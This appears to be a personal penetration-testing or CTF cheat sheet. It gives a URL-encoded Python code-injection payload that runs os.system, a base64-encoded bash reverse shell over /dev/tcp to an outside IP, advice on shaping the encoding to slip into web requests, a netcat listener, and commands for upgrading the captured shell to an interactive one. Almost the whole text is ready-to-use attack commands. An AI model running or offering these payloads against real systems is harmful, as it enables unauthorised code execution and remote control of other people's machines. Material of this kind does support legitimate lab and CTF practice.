
## Web

#### Code Injection

##### Python

```
')%2b__import__('os').system'('id')
```
replace id with base64 bash reverse shell
```
')%2b__import__('os').system'('echo YmFzaCAtYyAnYmFzaCAgLWkgPiYgL2Rldi90Y3AvMTkyLjE2OC4yOS4yMTEvOTAwMCAwPiYxJyAg | base64 -d | bash')
```


## Reverse Shells

#### Bash 
```
bash -c 'bash  -i >& /dev/tcp/10.10.10.112/9000 0>&1
```
Before using it in web request, convert it into base64, ensuring there is no special characters (+ or =), just by adding some exrta spcace here or there can remove them
```
echo -n "bash -c 'bash  -i >& /dev/tcp/10.10.10.112/9000 0>&1' " | base64
```
You can cross verify by listening on you machine first , and then running payload on another terminal
```
nc -nlvp 9000
```
```
echo YmFzaCAtYyAnYmFzaCAgLWkgPiYgL2Rldi90Y3AvMTkyLjE2OC4yOS4yMTEvOTAwMCAwPiYxJyAg | base64 -d | bash
```

Other Payloads


## Stabalize shell

#### with Python

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
OR
```
python3 -c 'import pty; pty.spawn("/bin/sh")'
```
Then
```
stty raw -echo; fg
```
`stty raw -echo` disables annoying input buffering issues.
`fg` brings the shell back to the foreground after stopping it with Ctrl+Z

#### without Python

Using script- This tricks the system into giving you a more interactive shell.
```
script /dev/null
```
Using script -qc bash /dev/null (A Better Option)
```
script -qc bash /dev/null
```
If bash is available:
```
/bin/bash -i
```
If sh is available:
```
/bin/sh -i
```
